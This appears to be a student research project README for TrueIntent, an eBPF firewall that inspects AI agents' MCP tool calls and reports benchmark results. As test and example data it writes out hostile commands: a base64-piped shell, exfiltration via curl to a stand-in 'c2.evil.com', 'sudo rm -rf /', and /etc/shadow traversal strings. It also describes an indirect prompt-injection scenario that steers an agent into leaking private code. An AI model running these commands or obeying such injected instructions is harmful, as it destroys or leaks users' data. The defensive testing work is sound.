# TrueIntent: eBPF-Driven MCP Inspection & Security Firewall

[![License: MIT](https://img.shields.io/badge/License-MIT-blue.svg)](LICENSE)

Kernel-boundary inspection and policy enforcement for the Model Context Protocol (MCP) over TLS connections.

---

## 1. Overview and Problem Statement

Autonomous AI agents use the Model Context Protocol (MCP) to interact with external tools, execute system commands, access files, and communicate with services over HTTPS/TLS connections.

Existing defenses rely primarily on in-process guardrails (such as SDK wrappers or local middleware proxies). These approaches have several operational limitations:
* **Intrusive Integration:** Requiring modifications to agent source code or SDK client configurations.
* **TLS Blind Spot:** Traditional network firewalls and packet sniffers observe only encrypted TLS records, unable to inspect plaintext JSON-RPC payloads.
* **Process Coupling:** In-process guardrails share memory and execution context with the agent. If the agent process is compromised or executes instructions outside the wrapped SDK, controls can be bypassed or disabled.
* **Evasion Vulnerabilities:** Basic keyword matching fails when payloads use character encoding, multi-turn staging, or shell quote splitting.

TrueIntent addresses these issues by operating at the Linux kernel boundary using extended Berkeley Packet Filters (eBPF). By attaching uprobes to OpenSSL (`libssl.so`), TrueIntent observes plaintext tool invocations immediately before encryption and after decryption. A four-layer pipeline performs stream reconstruction, capability validation, payload deobfuscation, and semantic threat inspection without modifying agent or MCP server code.

```text
+----------------------------------------------------------------------------------------+
|                                   LINUX USER SPACE                                     |
|                                                                                        |
|   +---------------------+       HTTPS / TLS 1.3 JSON-RPC       +-------------------+   |
|   |   AI Agent / LLM    | -----------------------------------> |  MCP Tool Server  |   |
|   | (Groq LPU / xAI)    |                                      |  (127.0.0.1:8443) |   |
|   +----------+----------+                                      +---------^---------+   |
|              |                                                           |             |
|              v                                                           |             |
|       +--------------+                                                   |             |
|       |  libssl.so   |                                                   |             |
|       | (SSL_write / |                                                   |             |
|       |  SSL_read)   |                                                   |             |
|   +---+------+-------+---------------------------------------------------+---------+   |
|   |          | (uprobe event hook: plaintext copy)                                 |   |
+---|----------|---------------------------------------------------------------------|---+
|   |          v                                                                     |   |
|   |   +--------------------------------------------------------------+             |   |
|   |   | LINUX KERNEL (eBPF)                                          |             |   |
|   |   | Module 1: eBPF Interceptor (sslsniff / BCC uprobes)          |             |   |
|   |   +------------------------------+-------------------------------+             |   |
|   +----------------------------------|---------------------------------------------+   |
|                                      | Structured RingBuffer Stream                    |
|       +------------------------------v-------------------------------+                 |
|       | TRUEINTENT 4-LAYER ANALYSIS ENGINE                           |                 |
|       |                                                              |                 |
|       | Module 2: Stream Parser (TCP Reassembly & JSON-RPC Decoder)  |                 |
|       +------------------------------+-------------------------------+                 |
|                                      | Clean Tool Call Packet                          |
|       +------------------------------v-------------------------------+                 |
|       | Layer 1: Capability Policy Engine (module3-policy/)          |                 |
|       | Enforces tool schema & canonical path whitelist              |                 |
|       +------------------------------+-------------------------------+                 |
|                                      | Passed Schema                                   |
|       +------------------------------v-------------------------------+                 |
|       | Layer 2: Deobfuscation Engine (AdvancedDeobfuscator)         |                 |
|       | Unmasks Base64, Hex, URL, Unicode, and Quote Splitting       |                 |
|       +------------------------------+-------------------------------+                 |
|                                      | Normalized Payload                              |
|       +------------------------------v-------------------------------+                 |
|       | Layer 3: Semantic Threat Inspector (module4-semantic/)       |                 |
|       | Scans for C2 exfiltration, privesc, shells, injection        |                 |
|       +------------------------------+-------------------------------+                 |
|                                      | Decision Verdict                                |
|                                      v                                                 |
|       +--------------------------------------------------------------+                 |
|       | Layer 4: IPS Enforcement                                     |                 |
|       | • Benign Request  --> HTTP 200 Allow                         |                 |
|       | • Threat Detected --> HTTP 403 Forbidden Drop Signal         |                 |
|       |   (Out-of-band POST to :8444/ips-control) -------------------+                 |
|       +--------------------------------------------------------------+                 |
+----------------------------------------------------------------------------------------+
```

---

## 2. Architecture and Pipeline Components

TrueIntent operates as a modular, decoupled pipeline:

* **Module 1: eBPF Interceptor (`module1-interceptor/`)**  
  Attaches eBPF user-space probes (uprobes) to `SSL_write` and `SSL_read` functions in OpenSSL (`libssl.so.3`). It extracts plaintext socket buffers across active connections without breaking the TLS session and streams events (`conn_id`, `data`, timestamp) into user space via a BCC ring buffer.
* **Module 2: Stream Parser (`module2-parser/`)**  
  Maintains connection-specific buffers to handle TCP segmentation and fragmented TLS writes. It strips HTTP/SSE framing, handles batched tool calls, and extracts reconstructed JSON-RPC 2.0 objects. Malformed or unparseable messages are flagged as invalid.
* **Layer 1: Capability Policy Engine (`module3-policy/`)**  
  Enforces a fail-closed, default-deny capability policy (`policy.json`). It verifies whether an agent is permitted to invoke the target tool, validates parameter schemas, and canonicalizes file paths (resolving `..`, `%2f`, and null bytes) against an allowed directory prefix.
* **Layer 2: Deobfuscation Engine (`module4-semantic/inspector.py`)**  
  Recursively unwraps obfuscated payloads up to 10 iterations. Handled schemes include Base64, hexadecimal escapes (`\x..`), URL encoding, Unicode variations, and shell quote concatenation (e.g., `s''u'd'o`).
* **Layer 3: Semantic Threat Inspector (`module4-semantic/inspector.py`)**  
  Evaluates normalized command and query parameters against 60+ threat signatures mapped to the OWASP LLM Top 10 and MITRE ATLAS matrices. Covered categories include unauthorized data exfiltration, reverse TCP shells, privilege escalation (`sudo`, `chmod +s`), destructive actions (`rm -rf`), persistence (`crontab`, `authorized_keys`), and command chaining (`;`, `&&`, `|`, `$(...)`).
* **Layer 4: IPS Enforcement (`demo-ips/server.py` & `inspector.py`)**  
  Applies decisions out-of-band to terminate malicious requests before execution.

---

## 3. Enforcement Mechanism

The eBPF uprobes on `SSL_write` and `SSL_read` function as passive observability hooks; **uprobes do not directly drop or modify packets inside the Linux kernel**. Active enforcement operates as follows:

1. **Interception & Detection:** The eBPF interceptor forwards plaintext buffers through the user-space pipeline (`parser.py` -> `engine.py` -> `inspector.py`).
2. **Out-of-Band Drop Signal:** When Layer 1 or Layer 3 identifies a violation, `inspector.py` (or the evaluation agent) issues an HTTP POST request to the server's dedicated IPS control endpoint:
   ```http
   POST http://127.0.0.1:8444/ips-control
   Content-Type: application/json

   {"action": "block", "request_id": 2}
   ```
3. **Connection Termination:** The MCP server (`demo-ips/server.py`), listening on port 8443 for TLS MCP requests and port 8444 for IPS control, records the blocked `request_id` in memory (`blocked_requests`). When the corresponding tool call arrives on port 8443, the server aborts processing and returns an **HTTP 403 Forbidden** error response:
   ```json
   {
     "jsonrpc": "2.0",
     "id": 2,
     "error": {
       "code": -32000,
       "message": "CRITICAL: Blocked by TrueIntent eBPF IPS Enforcement"
     }
   }
   ```
   No system command or restricted file access is executed.

---

## 4. Empirical Evaluation (Stage-I Benchmark)

The system was evaluated using an end-to-end benchmark of 50 tests consisting of 44 attack prompts and 6 benign baseline developer operations. Attack prompts were sampled from established public corpora:
* **UIUC InjecAgent:** 12 cases (tool exfiltration, privilege escalation, file tampering, persistence)
* **Microsoft BIPIA:** 12 cases (indirect prompt injection, reverse shells, clipboard/screen capture)
* **Meta CyberSecEval:** 12 cases (jailbreaks, roleplay bypass, token smuggling, payload splitting)
* **PayloadsAllTheThings & SecLists:** 8 cases (Base64 pipes, hex escapes, quote concatenation, traversal)
* **Control Baseline:** 6 benign operations (`ping`, `git status`, `uptime`, `df -h`, public GitHub issue read, baseline documentation read)

### Two-Stage Evaluation Design
1. **Stage 1 (LLM Agent Alignment):** Each prompt is dispatched to a live LLM agent (Groq-hosted, `temperature=0.0`, `max_tokens=512`). The agent either refuses the request based on its safety alignment or generates a tool invocation.
2. **Stage 2 (TrueIntent Firewall):** Any tool call generated by the agent is sent across the TLS link and inspected by TrueIntent.

### Summary of Results

| Metric | Target | Result (Stage-I Report) | Result (Results CSV) | Status |
| :--- | :---: | :---: | :---: | :---: |
| **Attack Prompts Evaluated** | - | 44 | 44 | - |
| **Agent Self-Refusal Rate** | Baseline | 54.5% (24 / 44) | 47.7% (21 / 44) | - |
| **Agent Fooled (Tool Dispatched)** | - | 45.5% (20 / 44) | 52.3% (23 / 44) | - |
| **Firewall Bypass Rate** | 0% | **0% (0 / 20 blocked)** | **0% (0 / 23 blocked)** | **Met** |
| **Benign Prompts Evaluated** | - | 6 | 6 | - |
| **Benign Clean Executed** | 100% | 83.3% (5 / 6) | 83.3% (5 / 6) | - |
| **False-Positive Rate (FPR)** | $\le 5\%$ | **16.7% (1 / 6)** | **16.7% (1 / 6)** | **Not Met** |
| **Mean Pipeline Latency** | < 1 ms | **~0.70 ms** | **0.71 ms** (outlier 7.98 ms) | **Met** |

*Note on False Positive:* Test `BENIGN-06` (`read_file BASELINE_VERSION.md`) was blocked because the file resided outside the restricted sandbox root configured in `policy.json`. This was a policy path tuning configuration, not a pattern matching failure.

### Layer Contributions (Attacks Reaching Firewall)

| Layer | Stage-I Report Count | Results CSV Count | Primary Attack Types Blocked |
| :--- | :---: | :---: | :--- |
| **Layer 1: Capability Policy** | 7 | 8 | Disallowed tools (`fetch_url`), forbidden paths (`/etc/shadow`, `~/.ssh/id_rsa`, `.env`) |
| **Layer 2: Deobfuscation Engine** | 3 | 3 | Base64-encoded shell pipes, hex-encoded execution |
| **Layer 3: Semantic Inspector** | 10 | 12 | Command chaining (`;`, `&&`, `\|`), reverse shells (`socket`, `nc -e`), data exfiltration (`curl -X POST`, `rsync`) |
| **Total Blocked by TrueIntent** | **20** | **23** | **Zero bypasses on attacks that fooled the agent** |

### Latency and Overhead Breakdown (Ubuntu 24.04, Kernel 6.8)

| Component / Measurement | Baseline | With TrueIntent | Added Overhead |
| :--- | :---: | :---: | :---: |
| **Local Tool Execution (`ping`)** | 0.84 ms | 1.98 ms | +1.14 ms |
| **Layer 1 Policy Evaluation** | - | 0.16 ms | 0.16 ms |
| **Layer 2 Deobfuscation Scan** | - | 0.45 ms | 0.45 ms |
| **Layer 3 Semantic Scan** | - | 0.58 ms | 0.58 ms |
| **Kernel Wire Interception** | - | 0.08 ms | 0.08 ms |
| **Full Sequential Layer Sum** | - | 1.27 ms | 1.27 ms |
| **Mean Benchmark Latency** | - | **0.71 ms** | **0.71 ms** |
| **Model Inference Turn (Reference)** | ~320 ms | ~322 ms | Negligible (~0.2%) |

*Note on Latency Sum vs. Benchmark Mean:* The sum of isolated layer benchmarks equals 1.27 ms, whereas the observed benchmark average was ~0.71 ms. This occurs because the pipeline short-circuits on failure: requests failing Layer 1 schema or path checks exit early, skipping Layer 2 and Layer 3 evaluation.

### Research Hypotheses Verification

| Hypothesis | Description | Pass Criterion | Empirical Evidence | Verdict |
| :--- | :--- | :--- | :--- | :---: |
| **H1** | **No Bypass** | Bypass rate = 0% on attacks reaching firewall | 0 of the attacks that fooled the agent were executed | **Supported** *(on tested set)* |
| **H2** | **Low Overhead** | Pipeline latency < 1 ms per call | Benchmark mean latency was ~0.71 ms | **Supported** |
| **H3** | **Low False Positives** | False-positive rate $\le 5\%$ | 1 of 6 benign calls blocked (16.7%) | **Not Supported** |
| **H4** | **Evasion Robustness** | 100% of evasion attacks reaching firewall blocked | All evasion payloads reaching firewall were unmasked and blocked | **Supported** *(on tested payloads)* |

---

## 5. System Requirements and Prerequisites

* **Operating System:** Linux Ubuntu 22.04 LTS or 24.04 LTS (Linux Kernel $\ge 5.15$, tested on 6.8)
* **Kernel Permissions:** `root` or `sudo` privileges (required to load eBPF programs via BCC)
* **OpenSSL Library:** `libssl.so.3` (typically located at `/usr/lib/x86_64-linux-gnu/libssl.so.3`)
* **Python Runtime:** Python 3.10+

### System Packages Installation
```bash
sudo apt update
sudo apt install -y bpfcc-tools linux-headers-$(uname -r) python3-bpfcc python3-pip git curl
pip3 install requests
```

Verify OpenSSL availability:
```bash
ldconfig -p | grep libssl.so
```

---

## 6. Execution and Quickstart Guide

### Service Endpoints and Port Allocations

| Component | Endpoint | Source File | Purpose |
| :--- | :--- | :--- | :--- |
| **TLS MCP Server** | `https://127.0.0.1:8443/mcp` | `demo-ips/server.py` | Local HTTPS server executing tools (`ping`, `read_file`, `execute_command`) |
| **IPS Control Plane** | `http://127.0.0.1:8444/ips-control` | `demo-ips/server.py` | Out-of-band endpoint for request blocking and state clearing |
| **Web Flow Visualizer** | `http://127.0.0.1:8080` | `frontend/app.py` | Browser UI showing packet routing, layer checks, and telemetry |
| **Audit Dashboard** | `http://127.0.0.1:5000` | `demo-ips/dashboard.py` | Local monitoring dashboard for event logs |

---

### Step 1: Start Core Services and Pipeline

To start the TLS server, dashboard, 4-layer inspection pipeline, and visualizer simultaneously:
```bash
sudo bash run_all.sh
```

Alternatively, run components across dedicated terminals:

**Terminal 1 (Local TLS MCP Server):**
```bash
cd demo-ips
python3 server.py
```

**Terminal 2 (eBPF Interceptor and Inspection Pipeline):**
```bash
sudo python3 -u module1-interceptor/sniff_bcc_simple.py 2>&1 | \
  python3 -u module2-parser/parser.py 2>&1 | \
  python3 -u module3-policy/engine.py 2>&1 | \
  python3 -u module4-semantic/inspector.py
```

**Terminal 3 (Web Flow Visualizer):**
```bash
./run_visualizer.sh
```
Open **`http://127.0.0.1:8080`** in a browser to monitor request execution.

---

### Step 2: Send Test Requests via cURL

**Benign Tool Invocation (`ping`):**
```bash
curl -sk -X POST https://127.0.0.1:8443/mcp \
  -H "X-API-Key: qucHMIbXHvj5JiVjPYSpkotBtDJeOe9e5OzreZPfrZE" \
  -H "Content-Type: application/json" \
  -d '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"ping","arguments":{"host":"127.0.0.1"}}}'
```
*Expected Server Output:* `HTTP 200 OK` with `{"jsonrpc": "2.0", "id": 1, "result": {"status": "success", ...}}`.

**Malicious Command Injection (`sudo rm -rf`):**
```bash
curl -sk -X POST https://127.0.0.1:8443/mcp \
  -H "X-API-Key: qucHMIbXHvj5JiVjPYSpkotBtDJeOe9e5OzreZPfrZE" \
  -H "Content-Type: application/json" \
  -d '{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"execute_command","arguments":{"cmd":"sudo rm -rf /"}}}'
```
*Expected Server Output:* `HTTP 403 Forbidden` with `CRITICAL: Blocked by TrueIntent eBPF IPS Enforcement`.

---

### Step 3: Run Automated Pipeline Tests

Execute the automated integration suite:
```bash
sudo bash test_full_pipeline.sh
```
This tests benign calls, command injection rejection, path traversal prevention, obfuscation handling, rate limiting, and API key authentication.

To run the 50-test benchmark harness:
```bash
python3 module7-evaluation/run_50_test_agent_evaluation.py
```
Results are logged to `module7-evaluation/evaluation_50_results.csv`.

---

## 7. Real-World Attack Scenarios Implemented

The repository contains concrete attack and demonstration scenarios:

1. **Indirect Prompt Injection (`demo-indirect-injection/demonstrate_attack.py`):**  
   Simulates an agent instructed to read an untrusted public GitHub issue (`public_repo/issue_42.json`). The issue contains hidden prompt instructions ordering the agent to exfiltrate private code (`victim_workspace/private_repo/proprietary_ai_algorithm.py`). TrueIntent's Layer 1 policy blocks the file read outside permitted workspace directories.
2. **Path Traversal Attacks:**  
   Attempts to access system secrets via `read_file` (`/etc/shadow`, `/etc/passwd%00.png`, `/..%2f..%2f..%2fetc/shadow`). Blocked at Layer 1 via path canonicalization.
3. **Obfuscated Shell Invocations:**  
   Commands piped through Base64 or hex decoding routines (`echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | sh`). Unwrapped by Layer 2 and blocked by Layer 3 signatures.
4. **Outbound Data Exfiltration:**  
   Commands attempting to leak files to remote infrastructure (`curl -X POST -d @file http://c2.evil.com`). Blocked at Layer 3 by command pattern checks.

---

## 8. Limitations

* **Sample Size Constraints:** The evaluation used a sampled corpus of 44 attack prompts and 6 benign cases. While zero bypasses were observed among attacks reaching the firewall, this does not constitute proof that bypasses cannot exist. Similarly, the 16.7% false-positive rate is derived from a limited set of 6 benign tests.
* **Firewall Not Tested on Refused Attacks:** 24 of 44 attacks (in the report) were refused by the LLM agent's internal safety alignment. The firewall was not directly exercised against those refused prompts in the live pipeline. A true firewall-only detection rate requires direct replay.
* **OpenSSL Library Specificity:** TrueIntent currently instruments `libssl.so` via uprobes. Traffic from runtimes with statically linked TLS stacks (such as Go standard library `crypto/tls`, BoringSSL, or Rust `rustls`) does not traverse `libssl` symbols and is not intercepted.
* **Unidirectional Tool Request Inspection:** Stage-I inspects outgoing tool call parameters. Tool execution results and server responses returned to the agent are not inspected for secondary prompt injections.
* **Single Evaluation Environment:** Tests were executed on a single hardware and operating system configuration (Ubuntu 24.04 LTS, Linux kernel 6.8).

---

## 9. Roadmap (Stage-II)

* **Direct Benchmark Replay:** Replay full benchmark sets (InjecAgent 62-tool suite, BIPIA code attacks, CyberSecEval 251 prompt injection cases) directly through the firewall pipeline without relying on agent generation.
* **Benign Set Expansion & Policy Tuning:** Expand benign test suites across standard developer workloads and refine path configuration schemas to reduce the false-positive rate ($\le 5\%$).
* **Additional TLS Library Instrumentation:** Add uprobe attachment targets for GnuTLS, BoringSSL, and Go `crypto/tls`.
* **Bidirectional Response Inspection:** Intercept tool response payloads returning from MCP servers to protect agents against indirect injection embedded in retrieved data.
* **Throughput and Concurrency Stress Testing:** Benchmark connection scaling, latency profiles, and packet handling limits under high-concurrency loads.
* **Adaptive Adversarial Testing:** Test evasion robustness against automated search and adaptive mutation payloads designed specifically to circumvent static regex filters.
* **Centralized Audit Logging and Administration Dashboard:** Expand persistent HMAC audit logs into an administrative management interface.

---

## 10. Repository Directory Structure

The repository structure reflects the files present on disk in the `testing` branch:

```text
MCP-Project/
├── demo-indirect-injection/          # Indirect prompt injection scenario
│   ├── public_repo/                  # Simulated untrusted public issues
│   │   └── issue_42.json             # Malicious prompt injection payload
│   ├── victim_workspace/             # Protected simulated private repository
│   │   └── private_repo/
│   │       ├── .env
│   │       └── proprietary_ai_algorithm.py
│   └── demonstrate_attack.py         # Multi-turn injection demonstration script
├── demo-ips/                         # Local TLS server and IPS demonstration
│   ├── agent.py                      # Local test agent
│   ├── agent_cloud.py                # Cloud LLM client
│   ├── dashboard.py                  # Event audit monitoring dashboard (port 5000)
│   ├── groq_agent.py                 # Groq cloud execution client
│   ├── server.py                     # TLS MCP server (8443) and IPS control plane (8444)
│   └── test_rate_limit.py            # Rate limiting test harness
├── docs/                             # Academic report documentation
│   ├── README.md                     # Documentation hub
│   ├── STAGE-I-PROJECT-REPORT.md     # Complete Stage-I academic report
│   ├── TrueIntent_Final.pdf          # Full compiled report PDF
│   └── TrueIntent_Stage_1_Report.pdf # Stage-I report PDF
├── frontend/                         # Interactive Flow Visualizer
│   ├── app.py                        # Flask server for visualizer (port 8080)
│   └── index.html                    # Visualizer UI and Kernel Lab probes
├── module1-interceptor/              # eBPF Kernel Interception
│   ├── build.sh                      # eBPF compilation script
│   ├── cert.pem / key.pem            # Self-signed TLS test certificates
│   ├── common.h                      # eBPF event structure definitions
│   ├── setup_ebpf.sh                 # Environment setup script
│   ├── sniff.py                      # Python socket fallback sniffer
│   ├── sniff_bcc.py                  # BCC-based libssl uprobe interceptor
│   ├── sniff_bcc_simple.py           # Simplified BCC interceptor used in pipeline
│   ├── sslsniff.bpf.c                # eBPF C program hooking SSL_write / SSL_read
│   └── vmlinux.h                     # Generated kernel BPF headers
├── module2-parser/                   # Stream Reassembly & JSON-RPC Parsing
│   ├── parser.py                     # Stream-aware reassembly and JSON-RPC parser
│   └── test_parser.py                # Reassembly and framing unit tests
├── module3-policy/                   # Capability Policy Engine (Layer 1)
│   ├── policies/                     # Policy rulesets (defaults, overrides, scans)
│   ├── audit_logger.py               # HMAC-chained audit logging engine
│   ├── auth.py                       # API key hashing and authentication manager
│   ├── engine.py                     # Pipeline policy enforcement adapter
│   ├── policy.json                   # Tool and path capability definitions
│   ├── policy.py                     # Core policy evaluation logic
│   ├── secure_temp.py                # Secure temporary file management
│   └── test_validation.py            # Policy and schema validation unit tests
├── module4-semantic/                 # Semantic Threat Inspector (Layers 2 & 3)
│   ├── inspector.py                  # ThreatDetector and AdvancedDeobfuscator
│   ├── test_evasion.py               # Obfuscation and encoding evasion unit tests
│   ├── test_parity.py                # Detection parity verification suite
│   └── proxy/                        # Extracted Meta mcpguard reference validator
├── module6-adversarial/              # Adversarial Red-Team Suites
│   ├── attack_corpus.json            # Red-team test cases
│   ├── runner.py                     # Adversarial test runner
│   └── attack_suite/                 # Sourced attack suites and unified corpus
│       ├── 01_agent_tool_injections/ # InjecAgent attack definitions
│       ├── 02_indirect_prompt_injections/ # BIPIA prompt injection sets
│       ├── 03_llm_cybersecurity_evals/ # CyberSecEval prompt injection cases
│       ├── 04_os_command_injections/ # SecLists / PayloadsAllTheThings commands
│       ├── 05_path_traversal_and_lfi/ # Directory traversal attack sets
│       ├── download_benchmarks.sh    # Upstream corpus acquisition script
│       ├── generate_unified_corpus.py# Unified corpus generation script
│       └── unified_attack_corpus.json# Combined normalized attack vector database
├── module7-evaluation/               # Empirical Evaluation Suites
│   ├── benign_corpus.json            # Benign baseline payload set
│   ├── evaluation_50_results.csv     # 50-test benchmark empirical results
│   ├── evaluation_results.csv        # Baseline 8-test evaluation log
│   ├── harness.py                    # Metric calculation script
│   ├── run_50_test_agent_evaluation.py # 50-test end-to-end evaluation runner
│   ├── run_comprehensive_opensource_benchmark.py # Expanded benchmark runner
│   ├── run_full_ai_agent_pipeline_eval.py # Full pipeline evaluation runner
│   ├── run_meta_microsoft_deep_eval.py # Meta/Microsoft deep evaluation runner
│   └── run_official_repo_evaluation.py # Upstream repository evaluation runner
├── testserver/                       # Standalone testing server
│   ├── cert.pem / key.pem
│   └── server.py
├── EVALUATION.md                     # Detailed evaluation walkthrough and metrics
├── grok_agent.py                     # CLI agent using OpenAI-compatible tool loop
├── interactive_test.py               # Interactive CLI testing tool
├── PRESENTATION_GUIDE.md             # Technical viva and presentation guide
├── REPOSITORIES_EXPLANATION.md       # Upstream benchmark provenance guide
├── run_all.sh                        # Master service launcher script
├── run_visualizer.sh                 # Visualizer frontend launcher script
├── test_full_pipeline.sh             # End-to-end automated pipeline test script
└── README.md
```

---

## 11. Configuration and LLM Agent Notes

* **Configuration File (`env/.env`):**  
  The CLI agent (`grok_agent.py`) and visualizer read API credentials from `env/.env`. Expected variables:
  * `grokapi` or `GROK_API_KEY`: xAI Grok API key.
  * `GROK_MODEL`: Model identifier (defaults to `grok-2-latest`).
  * `GROK_BASE_URL`: API base URL (defaults to `https://api.x.ai/v1`).
  * `GROQ_API_KEY`: API key for Groq Cloud LPU inference.
* **Model Identifiers:**  
  * `grok-2-latest`: Default model in `grok_agent.py`.
  * `openai/gpt-oss-20b`: Used in `demo-ips/groq_agent.py` [VERIFY availability on Groq endpoint].
  * `qwen/qwen3.8-27b` and `openai/gpt-oss-120b`: Cited in the Stage-I report as evaluation candidates [VERIFY availability on target provider].

---

## 12. Credits and Acknowledgements

* **Development Team:** Developed by a team of three undergraduate engineers: Mohammad Moinuddin Hasan, Soham Chafale, and Pushendra Vedak at SIES Graduate School of Technology (Autonomous), affiliated with the University of Mumbai, under the guidance of Prof. Sheetal Kadam. AI-assisted development was conducted using Google Antigravity.
* **BCC Project:** eBPF uprobe attachment patterns and interception logic are adapted from the IO Visor BCC project's `sslsniff` tool.
* **Meta MCPGuard:** Semantic inspection argument validation structures in `module4-semantic/proxy/` are derived from Meta's open-source `mcpguard-dynamic` reference implementation.
* **Evaluation Corpora:** Evaluation prompts incorporate test structures from Meta CyberSecEval, Microsoft BIPIA, UIUC InjecAgent, PayloadsAllTheThings, and SecLists.
